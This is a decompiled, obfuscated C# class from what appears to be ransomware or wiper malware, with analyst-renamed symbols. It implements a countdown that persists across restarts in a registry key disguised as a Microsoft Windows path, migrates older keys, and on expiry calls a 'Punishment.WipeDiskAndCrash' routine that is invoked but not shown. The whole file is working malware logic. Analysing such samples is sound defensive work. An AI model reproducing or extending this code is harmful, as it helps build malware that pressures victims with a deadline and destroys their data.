using System;
using System.Runtime.CompilerServices;
using System.Threading;
using System.Windows.Forms;
using Microsoft.Win32;

// Token: 0x0200001E RID: 30
public class CountdownTimer : IDisposable  // was E6BEA1B3
{
	// Token: 0x14000001 RID: 1
	// (add) Token: 0x06000105 RID: 261 RVA: 0x001768A0 File Offset: 0x00174CA0
	// (remove) Token: 0x06000106 RID: 262 RVA: 0x001768E4 File Offset: 0x00174CE4
	public event Action<string> TextChanged  // was 39A0513C
	{
		[CompilerGenerated]
		add
		{
			Action<string> action = this.textChanged;
			Action<string> action2;
			do
			{
				action2 = action;
				Action<string> action3 = (Action<string>)CallProxy.Targets[107 /*Delegate.Combine*/](action2, value);
				action = Interlocked.CompareExchange<Action<string>>(ref this.textChanged, action3, action2);
			}
			while (action != action2);
		}
		[CompilerGenerated]
		remove
		{
			Action<string> action = this.textChanged;
			Action<string> action2;
			do
			{
				action2 = action;
				Action<string> action3 = (Action<string>)CallProxy.Targets[418 /*Delegate.Remove*/](action2, value);
				action = Interlocked.CompareExchange<Action<string>>(ref this.textChanged, action3, action2);
			}
			while (action != action2);
		}
	}

	// Token: 0x06000107 RID: 263 RVA: 0x0016C348 File Offset: 0x0016A748
	public CountdownTimer()
	{
		CallProxy.Targets[324 /*object..ctor*/](this);
		object timerObject = CallProxy.Targets[221 /*new Timer*/]();
		TimerShim.SetInterval(timerObject, 1000);
		this.timer = timerObject;
		CallProxy.Targets[256 /*Timer.Tick+=*/](this.timer, CallProxy.Targets[179 /*new EventHandler*/](this, ldftn(OnTimerTick)));
	}

	// Token: 0x06000108 RID: 264 RVA: 0x00176928 File Offset: 0x00174D28
	public void Start(int hours)  // was E40A6F0E
	{
		if (hours < 0)
		{
			hours = 0;
		}
		int storedSeconds = CountdownTimer.ReadStoredSeconds();
		if (storedSeconds > 0)
		{
			DateTime dateTime = CallProxy.Targets[434 /*DateTime.Now*/]();
			this.deadline = CallProxy.Targets[283 /*AddSeconds*/](ref dateTime, (double)storedSeconds);
		}
		else
		{
			if (storedSeconds == 0)
			{
				Program.LogEvent(CallProxy.Targets[39 /*Concat3*/]("countdown was expired — restarting from ", CallProxy.Targets[362 /*Int32.ToString*/](ref hours), "h"));
			}
			DateTime dateTime = CallProxy.Targets[434 /*DateTime.Now*/]();
			this.deadline = CallProxy.Targets[120 /*AddHours*/](ref dateTime, (double)hours);
			this.SaveRemaining();
		}
		Action<string> handler = this.textChanged;
		if (handler != null)
		{
			handler(CountdownTimer.FormatTime(this.Remaining));
		}
		TimerShim.Start(this.timer);
	}

	// Token: 0x06000109 RID: 265 RVA: 0x0016C3B4 File Offset: 0x0016A7B4
	public void PauseAndSave()  // was D43B6630
	{
		CallProxy.Targets[87 /*Timer.Stop*/](this.timer);
		this.SaveRemaining();
	}

	// Token: 0x0600010A RID: 266 RVA: 0x0016C3E0 File Offset: 0x0016A7E0
	public void StopAndClear()  // was F505E613
	{
		CallProxy.Targets[87 /*Timer.Stop*/](this.timer);
		CountdownTimer.DeleteCurrentKey();
	}

	// Token: 0x0600010B RID: 267 RVA: 0x00176A14 File Offset: 0x00174E14
	private static void DeleteCurrentKey()  // was A419EF0F
	{
		try
		{
			CallProxy.Targets[459 /*DeleteSubKeyTree*/](CallProxy.Targets[28 /*Registry.CurrentUser*/](), "Software\\Microsoft\\Windows\\CurrentVersion\\WinHost\\Countdown", false);
		}
		catch (Exception ex)
		{
			Program.LogEvent(CallProxy.Targets[2 /*Concat2*/]("countdown cleanup failed: ", CallProxy.Targets[228 /*Exception.Message*/](ex)));
		}
		CountdownTimer.DeleteLegacyKeys();
	}

	// Token: 0x0600010C RID: 268 RVA: 0x00176AA0 File Offset: 0x00174EA0
	private static void DeleteLegacyKeys()  // was AAAF54A6
	{
		try
		{
			CallProxy.Targets[459 /*DeleteSubKeyTree*/](CallProxy.Targets[28 /*Registry.CurrentUser*/](), "Software\\KernX\\Countdown", false);
		}
		catch (Exception ex)
		{
			Program.LogEvent(CallProxy.Targets[2 /*Concat2*/]("legacy countdown cleanup failed: ", CallProxy.Targets[228 /*Exception.Message*/](ex)));
		}
		try
		{
			CallProxy.Targets[459 /*DeleteSubKeyTree*/](CallProxy.Targets[28 /*Registry.CurrentUser*/](), "Software\\SystenKernX", false);
		}
		catch (Exception ex2)
		{
			Program.LogEvent(CallProxy.Targets[2 /*Concat2*/]("legacy countdown cleanup failed: ", CallProxy.Targets[228 /*Exception.Message*/](ex2)));
		}
	}

	// Token: 0x0600010D RID: 269 RVA: 0x0016C408 File Offset: 0x0016A808
	public void Dispose()
	{
		CallProxy.Targets[87 /*Timer.Stop*/](this.timer);
		CallProxy.Targets[68 /*Dispose*/](this.timer);
	}

	// Token: 0x17000019 RID: 25
	// (get) Token: 0x0600010E RID: 270 RVA: 0x00176B9C File Offset: 0x00174F9C
	private TimeSpan Remaining  // was 080B049A
	{
		get
		{
			TimeSpan timeSpan = CallProxy.Targets[388 /*DateTime -*/](this.deadline, CallProxy.Targets[434 /*DateTime.Now*/]());
			if (!CallProxy.Targets[445 /*TimeSpan >*/](timeSpan, CallProxy.Targets[96 /*TimeSpan.Zero*/]()))
			{
				return CallProxy.Targets[96 /*TimeSpan.Zero*/]();
			}
			return timeSpan;
		}
	}

	// Token: 0x0600010F RID: 271 RVA: 0x00176C08 File Offset: 0x00175008
	private static string FormatTime(TimeSpan remaining)  // was AC119A89
	{
		if (CallProxy.Targets[209 /*TimeSpan <*/](remaining, CallProxy.Targets[96 /*TimeSpan.Zero*/]()))
		{
			remaining = CallProxy.Targets[96 /*TimeSpan.Zero*/]();
		}
		return StringShim.Format("{0:D2}:{1:D2}:{2:D2}", (int)CallProxy.Targets[457 /*TotalHours*/](ref remaining), CallProxy.Targets[129 /*Minutes*/](ref remaining), CallProxy.Targets[132 /*Seconds*/](ref remaining));
	}

	// Token: 0x06000110 RID: 272 RVA: 0x00176CA0 File Offset: 0x001750A0
	private void SaveRemaining()  // was C4948C99
	{
		TimeSpan timeSpan = this.Remaining;
		CountdownTimer.WriteSecondsLeft((int)CallProxy.Targets[450 /*TotalSeconds*/](ref timeSpan));
	}

	// Token: 0x06000111 RID: 273 RVA: 0x00176CCC File Offset: 0x001750CC
	private static void WriteSecondsLeft(int seconds)  // was 11BB483B
	{
		try
		{
			if (seconds < 0)
			{
				seconds = 0;
			}
			using (RegistryKey key = RegistryKeyShim.CreateSubKey(RegistryShim.GetCurrentUser(), "Software\\Microsoft\\Windows\\CurrentVersion\\WinHost\\Countdown"))
			{
				if (key != null)
				{
					CallProxy.Targets[83 /*SetValue*/](key, "SecondsLeft", seconds, RegistryValueKind.DWord);
				}
			}
		}
		catch (Exception ex)
		{
			Program.LogEvent(CallProxy.Targets[2 /*Concat2*/]("countdown save failed: ", CallProxy.Targets[228 /*Exception.Message*/](ex)));
		}
	}

	// Token: 0x06000112 RID: 274 RVA: 0x0000922C File Offset: 0x0000762C
	private static int ReadStoredSeconds()  // was F48731B6
	{
		int seconds = CountdownTimer.ReadSecondsValue("Software\\Microsoft\\Windows\\CurrentVersion\\WinHost\\Countdown", "SecondsLeft");
		if (seconds != -1)
		{
			return seconds;
		}
		seconds = CountdownTimer.ReadSecondsValue("Software\\KernX\\Countdown", "SecondsLeft");
		if (seconds == -1)
		{
			seconds = CountdownTimer.ReadSecondsValue("Software\\SystenKernX", "CountdownSeconds");
		}
		if (seconds != -1)
		{
			CountdownTimer.WriteSecondsLeft(seconds);
			CountdownTimer.DeleteLegacyKeys();
		}
		return seconds;
	}

	// Token: 0x06000113 RID: 275 RVA: 0x00176D94 File Offset: 0x00175194
	private static int ReadSecondsValue(string keyPath, string valueName)  // was BFA77E81
	{
		try
		{
			using (RegistryKey key = CallProxy.Targets[134 /*OpenSubKey*/](CallProxy.Targets[28 /*Registry.CurrentUser*/](), keyPath))
			{
				object rawValue = ((key != null) ? RegistryKeyShim.GetValue(key, valueName) : null);
				if (rawValue == null)
				{
					return -1;
				}
				int seconds;
				if (IntShim.TryParse(ObjectShim.ToString(rawValue), ref seconds) && seconds >= 0)
				{
					return seconds;
				}
			}
		}
		catch (Exception ex)
		{
			Program.LogEvent(CallProxy.Targets[2 /*Concat2*/]("countdown read failed: ", CallProxy.Targets[228 /*Exception.Message*/](ex)));
		}
		return -1;
	}

	// Token: 0x06000114 RID: 276 RVA: 0x00176E88 File Offset: 0x00175288
	private void OnTimerTick(object sender, EventArgs e)  // was 990D56A1
	{
		TimeSpan timeSpan = this.Remaining;
		Action<string> handler = this.textChanged;
		if (handler != null)
		{
			handler(CountdownTimer.FormatTime(timeSpan));
		}
		int ticks = this.ticksSinceSave + 1;
		this.ticksSinceSave = ticks;
		if (ticks >= 15)
		{
			this.ticksSinceSave = 0;
			this.SaveRemaining();
		}
		if (TimeSpanShim.LessThanOrEqual(timeSpan, CallProxy.Targets[96 /*TimeSpan.Zero*/]()) && !this.punishmentTriggered)
		{
			this.punishmentTriggered = true;
			CallProxy.Targets[87 /*Timer.Stop*/](this.timer);
			Punishment.WipeDiskAndCrash();
		}
	}

	// Token: 0x04000108 RID: 264
	private const string CountdownKeyPath = "Software\\Microsoft\\Windows\\CurrentVersion\\WinHost\\Countdown";  // was 0308C1A8

	// Token: 0x04000109 RID: 265
	private const string SecondsLeftValueName = "SecondsLeft";  // was E598D7AE

	// Token: 0x0400010A RID: 266
	private const string LegacyCountdownKeyPath = "Software\\KernX\\Countdown";  // was B3160E9B

	// Token: 0x0400010B RID: 267
	private const string LegacyTypoKeyPath = "Software\\SystenKernX";  // was A3141FBE

	// Token: 0x0400010C RID: 268
	private const string LegacyTypoValueName = "CountdownSeconds";  // was CA943382

	// Token: 0x0400010D RID: 269
	private const int NoValue = -1;  // was C9BD659D

	// Token: 0x0400010E RID: 270
	private const int TickIntervalMs = 1000;  // was 7D01F703

	// Token: 0x0400010F RID: 271
	private const int SaveEveryTicks = 15;  // was B31A7931

	// Token: 0x04000110 RID: 272
	private readonly global::System.Windows.Forms.Timer timer;  // was 0AAAF0A8

	// Token: 0x04000111 RID: 273
	private DateTime deadline;  // was 3A257DA1

	// Token: 0x04000112 RID: 274
	private bool punishmentTriggered;  // was 2D3ABB2D

	// Token: 0x04000113 RID: 275
	private int ticksSinceSave;  // was 7189B0A6

	// Token: 0x04000114 RID: 276
	[CompilerGenerated]
	private Action<string> textChanged;  // was A02FC531
}
